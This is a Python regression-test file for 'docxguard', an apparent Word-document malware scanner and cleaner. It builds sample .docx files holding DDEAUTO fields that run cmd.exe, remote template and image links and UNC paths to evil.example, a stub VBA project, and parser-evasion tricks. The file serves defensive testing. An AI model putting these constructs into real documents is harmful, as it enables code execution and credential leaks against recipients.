"""Regression tests for ways an OOXML file could slip past docxguard.

docxguard matched regular expressions against raw XML text, so any other
spelling of the same document hid it: another namespace prefix, a default
namespace, character references, single-quoted attributes, Strict OOXML
namespaces, a field instruction split over several runs, a code part with an
unusual name, duplicate zip entries. Each case below once scanned without the
finding it deserves, or kept its payload through clean.
"""

import io
import json
import os
import shutil
import tempfile
import unittest
import zipfile

from tests import helpers

DOCXGUARD = helpers.DOCXGUARD
W = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
W_STRICT = "http://purl.oclc.org/ooxml/wordprocessingml/main"
R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
PKG_R = "http://schemas.openxmlformats.org/package/2006/relationships"
OFFICE_R = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"

CONTENT_TYPES = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Default Extension="dat" ContentType="application/vnd.ms-office.vbaProject"/>
<Default Extension="png" ContentType="image/png"/>
<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>"""

ROOT_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="%s">
<Relationship Id="rId1" Type="%s/officeDocument" Target="word/document.xml"/>
</Relationships>""" % (PKG_R, OFFICE_R)

DOC_RELS = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="%s">%%s</Relationships>""" % PKG_R


def document(body, prefix="w", uri=W):
    """A document.xml whose WordprocessingML namespace uses ``prefix`` (''
    for a default namespace). ``body`` is written with a 'w:' placeholder."""
    if prefix:
        decl = 'xmlns:%s="%s"' % (prefix, uri)
        body = body.replace("<w:", "<%s:" % prefix).replace("</w:", "</%s:" % prefix)
        body = body.replace(" w:", " %s:" % prefix)
        root = "%s:document" % prefix
        b = "%s:body" % prefix
    else:
        decl = 'xmlns="%s"' % uri
        body = body.replace("<w:", "<").replace("</w:", "</").replace(" w:", " ")
        root, b = "document", "body"
    return ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
            '<%s %s xmlns:r="%s"><%s>%s</%s></%s>' % (root, decl, R, b, body, b, root))


def field(*instr_pieces, shown="FIELD RESULT"):
    runs = "".join('<w:r><w:instrText xml:space="preserve">%s</w:instrText></w:r>' % p
                   for p in instr_pieces)
    return ('<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>%s'
            '<w:r><w:fldChar w:fldCharType="separate"/></w:r>'
            '<w:r><w:t>%s</w:t></w:r>'
            '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>' % (runs, shown))


PLAIN = '<w:p><w:r><w:t>ordinary body text</w:t></w:r></w:p>'
DDE = field(' DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/c calc.exe" ',
            shown="DDE RESULT")


def build(parts):
    """Write a zip from [(name, bytes or str)] (order kept, duplicates allowed)."""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in parts:
            z.writestr(name, data)
    return buf.getvalue()


def base_parts(doc_xml, doc_rels=""):
    return [("[Content_Types].xml", CONTENT_TYPES), ("_rels/.rels", ROOT_RELS),
            ("word/_rels/document.xml.rels", DOC_RELS % doc_rels),
            ("word/document.xml", doc_xml)]


class DocxEvasionBase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="docxguard-evasion.")
        self.addCleanup(shutil.rmtree, self.tmp, ignore_errors=True)

    def write(self, name, parts):
        p = os.path.join(self.tmp, name)
        with open(p, "wb") as fh:
            fh.write(build(parts))
        return p

    def scan(self, path):
        proc = helpers.run(DOCXGUARD, "scan", "--json", path)
        self.assertIn(proc.returncode, (0, 2), proc.stderr)
        r = json.loads(proc.stdout)
        return r["verdict"], {f["kind"] for f in r["findings"]}

    def clean(self, path, expect_rc=0):
        out = path[:-5] + ".clean.docx"
        proc = helpers.run(DOCXGUARD, "clean", "-q", path, "-o", out)
        self.assertEqual(proc.returncode, expect_rc, proc.stderr)
        self.assertNotIn("Traceback", proc.stderr)
        return out

    def all_xml(self, path):
        with zipfile.ZipFile(path) as z:
            return "".join(z.read(n).decode("utf-8", "replace") for n in z.namelist()
                           if not n.endswith("/"))

    def assert_dde_found_and_removed(self, path):
        verdict, kinds = self.scan(path)
        self.assertEqual(verdict, "LIKELY BLOCKED")
        self.assertIn("field:DDEAUTO", kinds)
        out = self.clean(path)
        self.assertNotIn("DDEAUTO", self.all_xml(out))
        self.assertIn("DDE RESULT", self.all_xml(out))       # visible text kept
        self.assertEqual(self.scan(out)[0], "CLEAN")


class NamespaceSpellingTests(DocxEvasionBase):
    def test_other_prefix(self):
        p = self.write("q.docx", base_parts(document(PLAIN + DDE, prefix="q")))
        self.assert_dde_found_and_removed(p)

    def test_default_namespace(self):
        p = self.write("default.docx", base_parts(document(PLAIN + DDE, prefix="")))
        self.assert_dde_found_and_removed(p)

    def test_strict_ooxml_namespace(self):
        p = self.write("strict.docx", base_parts(document(PLAIN + DDE, uri=W_STRICT)))
        self.assert_dde_found_and_removed(p)

    def test_w_prefix_bound_to_junk_namespace(self):
        # 'w' points somewhere meaningless; the real namespace is on 'q'.
        doc = document(PLAIN + DDE, prefix="q").replace(
            "<q:document ", '<q:document xmlns:w="urn:decoy" ', 1)
        p = self.write("decoy.docx", base_parts(doc))
        self.assert_dde_found_and_removed(p)


class FieldSpellingTests(DocxEvasionBase):
    def test_character_reference_in_instruction(self):
        f = field(" &#68;DEAUTO cmd.exe ", shown="DDE RESULT")
        p = self.write("charref.docx", base_parts(document(PLAIN + f)))
        self.assert_dde_found_and_removed(p)

    def test_instruction_split_across_runs(self):
        f = field(" INCLUDE", "PICTURE \"https://evil.example/x.png\" ",
                  shown="PICTURE RESULT")
        p = self.write("split.docx", base_parts(document(PLAIN + f)))
        verdict, kinds = self.scan(p)
        self.assertIn("field:INCLUDEPICTURE", kinds)
        out = self.clean(p)
        text = self.all_xml(out)
        self.assertNotIn("INCLUDE", text)
        self.assertNotIn("evil.example", text)
        self.assertIn("PICTURE RESULT", text)

    def test_unknown_field_is_neutralized(self):
        f = field(" FUTUREFETCH https://evil.example/ ", shown="UNKNOWN RESULT")
        p = self.write("unknown.docx", base_parts(document(PLAIN + f)))
        verdict, kinds = self.scan(p)
        self.assertEqual(verdict, "AT RISK")
        self.assertIn("field:unknown", kinds)
        out = self.clean(p)
        self.assertNotIn("FUTUREFETCH", self.all_xml(out))

    def test_benign_fields_are_kept(self):
        f = field(" PAGE ", shown="1") + field(' TOC \\o "1-3" ', shown="contents")
        p = self.write("benign.docx", base_parts(document(PLAIN + f)))
        self.assertEqual(self.scan(p)[0], "CLEAN")
        out = self.clean(p)
        text = self.all_xml(out)
        self.assertIn(" PAGE ", text)
        self.assertIn(" TOC ", text)


class RelationshipSpellingTests(DocxEvasionBase):
    def test_single_quotes_and_char_refs_in_rels(self):
        rel = ("<Relationship Id='rId9' Type='%s/attachedTemplate' "
               "Target='https://evil.example/t.dotm' TargetMode='&#69;xternal'/>" % OFFICE_R)
        p = self.write("rels.docx", base_parts(document(PLAIN), rel))
        verdict, kinds = self.scan(p)
        self.assertEqual(verdict, "LIKELY BLOCKED")
        self.assertIn("rel:attachedTemplate", kinds)
        out = self.clean(p)
        self.assertNotIn("evil.example", self.all_xml(out))
        self.assertEqual(self.scan(out)[0], "CLEAN")

    def test_uppercase_rels_part_name(self):
        rel = ('<Relationship Id="rId9" Type="%s/image" '
               'Target="https://evil.example/t.png" TargetMode="External"/>' % OFFICE_R)
        parts = base_parts(document(PLAIN), rel)
        parts[2] = ("word/_rels/document.xml.RELS", parts[2][1])
        p = self.write("upper.docx", parts)
        self.assertIn("rel:image", self.scan(p)[1])
        out = self.clean(p)
        self.assertNotIn("evil.example", self.all_xml(out))

    def test_vba_project_under_another_name(self):
        rel = ('<Relationship Id="rId9" Type="http://schemas.microsoft.com/office/'
               '2006/relationships/vbaProject" Target="macros.dat"/>')
        parts = base_parts(document(PLAIN), rel) + [("word/macros.dat", b"\xd0\xcf\x11\xe0VBA")]
        p = self.write("vba.docx", parts)
        verdict, kinds = self.scan(p)
        self.assertEqual(verdict, "LIKELY BLOCKED")
        self.assertIn("rel:vbaProject", kinds)
        out = self.clean(p)
        with zipfile.ZipFile(out) as z:
            self.assertNotIn("word/macros.dat", z.namelist())
        self.assertEqual(self.scan(out)[0], "CLEAN")

    def test_relationship_ids_are_per_part(self):
        # Dropping the dangerous rId9 of document.xml must not remove an
        # unrelated rId9 (an image) belonging to header1.xml.
        bad = ('<Relationship Id="rId9" Type="http://schemas.microsoft.com/office/'
               '2006/relationships/vbaProject" Target="macros.dat"/>')
        hdr_rels = DOC_RELS % ('<Relationship Id="rId9" Type="%s/image" '
                               'Target="media/logo.png"/>' % OFFICE_R)
        parts = base_parts(document(PLAIN), bad) + [
            ("word/macros.dat", b"VBA"),
            ("word/header1.xml", document(PLAIN).replace("document", "hdr")),
            ("word/_rels/header1.xml.rels", hdr_rels),
            ("word/media/logo.png", b"\x89PNG\r\n\x1a\n"),
        ]
        out = self.clean(self.write("ids.docx", parts))
        with zipfile.ZipFile(out) as z:
            self.assertIn('Id="rId9"', z.read("word/_rels/header1.xml.rels").decode())
            self.assertIn("word/media/logo.png", z.namelist())


class ReviewFindingTests(DocxEvasionBase):
    """Found by the docxguard adversarial review (2026-12-11)."""

    def test_lowercase_target_mode_is_external(self):
        # LibreOffice treats any TargetMode other than "Internal" as external.
        rel = ('<Relationship Id="rId9" Type="%s/image" '
               'Target="\\\\evil.example\\share\\x.png" TargetMode="external"/>' % OFFICE_R)
        p = self.write("tm.docx", base_parts(document(PLAIN), rel))
        verdict, kinds = self.scan(p)
        self.assertEqual(verdict, "LIKELY BLOCKED")
        self.assertIn("rel:image", kinds)
        out = self.clean(p)
        self.assertNotIn("evil.example", self.all_xml(out))

    def test_utf16be_main_part_without_bom_or_xml_name(self):
        # Word reads parts by content type; XML parsers detect UTF-16BE from
        # the first bytes even without a byte-order mark.
        doc = document(PLAIN + DDE).replace('encoding="UTF-8"', 'encoding="UTF-16"')
        ct = CONTENT_TYPES.replace("/word/document.xml", "/word/document.dat").replace(
            '<Default Extension="dat" ContentType="application/vnd.ms-office.vbaProject"/>', "")
        rels = ROOT_RELS.replace("word/document.xml", "word/document.dat")
        parts = [("[Content_Types].xml", ct), ("_rels/.rels", rels),
                 ("word/_rels/document.dat.rels", DOC_RELS % ""),
                 ("word/document.dat", doc.encode("utf-16-be"))]
        p = self.write("utf16.docx", parts)
        verdict, kinds = self.scan(p)
        self.assertIn("field:DDEAUTO", kinds)
        out = self.clean(p)
        with zipfile.ZipFile(out) as z:
            body = z.read("word/document.dat").decode("utf-8")
        self.assertNotIn("DDEAUTO", body)
        self.assertIn("DDE RESULT", body)

    def test_vml_image_src_url(self):
        pict = ('<w:p><w:r><w:pict><v:shape xmlns:v="urn:schemas-microsoft-com:vml">'
                '<v:imagedata src="\\\\evil.example\\share\\p.png"/></v:shape>'
                '</w:pict></w:r></w:p>')
        p = self.write("vml.docx", base_parts(document(PLAIN + pict)))
        verdict, kinds = self.scan(p)
        self.assertEqual(verdict, "LIKELY BLOCKED")
        self.assertIn("attr-url", kinds)
        out = self.clean(p)
        self.assertNotIn("evil.example", self.all_xml(out))
        self.assertEqual(self.scan(out)[0], "CLEAN")

    def test_unreadable_zip_entry_is_a_problem_not_a_crash(self):
        data = bytearray(build(base_parts(document(PLAIN))))
        # Set the central-directory compression method of document.xml to 9
        # (Deflate64), which Python's zipfile cannot read.
        cd = data.rfind(b"PK\x01\x02", 0, data.rfind(b"word/document.xml") + 1)
        data[cd + 10:cd + 12] = (9).to_bytes(2, "little")
        p = os.path.join(self.tmp, "deflate64.docx")
        with open(p, "wb") as fh:
            fh.write(data)
        verdict, kinds = self.scan(p)
        self.assertIn("parse-error", kinds)
        self.clean(p, expect_rc=1)


class PackageProblemTests(DocxEvasionBase):
    def test_duplicate_zip_entries(self):
        parts = base_parts(document(PLAIN + DDE)) + [("word/document.xml", document(PLAIN))]
        p = self.write("dup.docx", parts)
        verdict, kinds = self.scan(p)
        self.assertEqual(verdict, "LIKELY BLOCKED")
        self.assertIn("parse-error", kinds)
        out = self.clean(p, expect_rc=1)
        self.assertFalse(os.path.exists(out))

    def test_case_variant_duplicate_entries(self):
        parts = base_parts(document(PLAIN)) + [("word/Document.xml", document(PLAIN + DDE))]
        self.assertIn("parse-error", self.scan(self.write("case.docx", parts))[1])

    def test_dtd_is_refused(self):
        doc = document(PLAIN).replace(
            "?>\n", '?>\n<!DOCTYPE x [<!ENTITY e "DDEAUTO">]>\n', 1)
        verdict, kinds = self.scan(self.write("dtd.docx", base_parts(doc)))
        self.assertIn("parse-error", kinds)

    def test_malformed_xml_part(self):
        p = self.write("bad.docx", base_parts(document(PLAIN)[:-20]))
        verdict, kinds = self.scan(p)
        self.assertEqual(verdict, "LIKELY BLOCKED")
        self.assertIn("parse-error", kinds)
        self.clean(p, expect_rc=1)

    def test_minimal_document_is_clean(self):
        p = self.write("ok.docx", base_parts(document(PLAIN)))
        self.assertEqual(self.scan(p)[0], "CLEAN")
        out = self.clean(p)
        self.assertIn("ordinary body text", self.all_xml(out))


if __name__ == "__main__":
    unittest.main()
